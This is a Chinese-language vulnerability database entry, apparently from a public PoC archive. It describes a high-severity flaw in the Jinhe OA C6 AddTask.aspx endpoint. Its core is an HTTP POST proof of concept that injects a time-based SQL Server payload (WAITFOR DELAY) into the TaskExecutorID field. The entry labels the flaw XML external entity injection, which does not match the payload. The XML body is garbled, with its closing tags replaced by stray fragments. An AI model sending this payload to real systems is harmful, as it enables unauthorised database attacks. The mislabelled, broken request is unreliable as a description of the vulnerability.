---
title: 金和OA-C6 /c6/Jhsoft.Web.dailytaskmanage/AddTask.aspx XML 外部实体注入漏洞
cve: ''
severity: 高危
type: HW-2025,XML外部实体注入
vendor: 金和
product: 金和OA
published: '2025-07-28'
poc: Public
language: http
source: https://gobysec.net/updates#Jinhe
biupoc_url: https://poc.biu.life/ti/rODPTEna5ZgxbddBa5a2eQmXphGOvnMEri9o5iP6giGiairMxh-ey0JjgfYedWlg-_V_i3nyzfSWkqClTguYeeJxp8CDU2t_b90L6WH7-Jae_s3l4_n0-B1_MZi1RKJPBocvO93KsvQtdYWpWf-P
references:
- https://mrxn.net/jswz/jhsoft-AddTask-sqli-xxe.html
- https://www.xtcaq.com/nd.jsp?id=9446
- https://cn-sec.com/archives/4294684.html
- https://mrxn.net/tag/XXE/page/2
- https://github.com/eeeeeeeeee-code/POC
- https://www.yingjikeji.cn/sys-nd/667.html
---

# 金和OA-C6 /c6/Jhsoft.Web.dailytaskmanage/AddTask.aspx XML 外部实体注入漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/rODPTEna5ZgxbddBa5a2eQmXphGOvnMEri9o5iP6giGiairMxh-ey0JjgfYedWlg-_V_i3nyzfSWkqClTguYeeJxp8CDU2t_b90L6WH7-Jae_s3l4_n0-B1_MZi1RKJPBocvO93KsvQtdYWpWf-P) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **漏洞类型**：HW-2025,XML外部实体注入
- **影响产品**：金和OA
- **收录日期**：2025-07-28
- **PoC 状态**：Public

## 描述

金和 /c6/Jhsoft.Web.dailytaskmanage/AddTask.aspx 存在 XML 外部实体注入漏洞，攻击者可以通过构造恶意的 XML 请求来利用该漏洞。

## PoC

```http
POST /c6/Jhsoft.Web.dailytaskmanage/AddTask.aspx/ HTTP/1.1
Host:
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like
Gecko) Chrome/83.0.4103.116 Safari/537.36
Content-Type: application/xml
Connection: close
<root>
<Page>
<PageName>TaskDetect,"PageName>
,"Page>
<StartTime>2023-01-01 00:00:00,"StartTime>
<EndTime>2023-01-01 00:00:00,"EndTime>
<TaskExecutorID>3');WAITFOR DELAY'0:0:5'&" ,"TaskExecutorID>
,"root>
```

独立文件：[`pocs/2025/2025_金和oa-c6-c6-jhsoft-web-dailytaskmanage-addtask-aspx-xml-外部实体注入漏洞.http`](../../pocs/2025/2025_金和oa-c6-c6-jhsoft-web-dailytaskmanage-addtask-aspx-xml-外部实体注入漏洞.http)


## 参考链接

- 来源：https://gobysec.net/updates#Jinhe
- https://mrxn.net/jswz/jhsoft-AddTask-sqli-xxe.html
- https://www.xtcaq.com/nd.jsp?id=9446
- https://cn-sec.com/archives/4294684.html
- https://mrxn.net/tag/XXE/page/2
- https://github.com/eeeeeeeeee-code/POC
- https://www.yingjikeji.cn/sys-nd/667.html
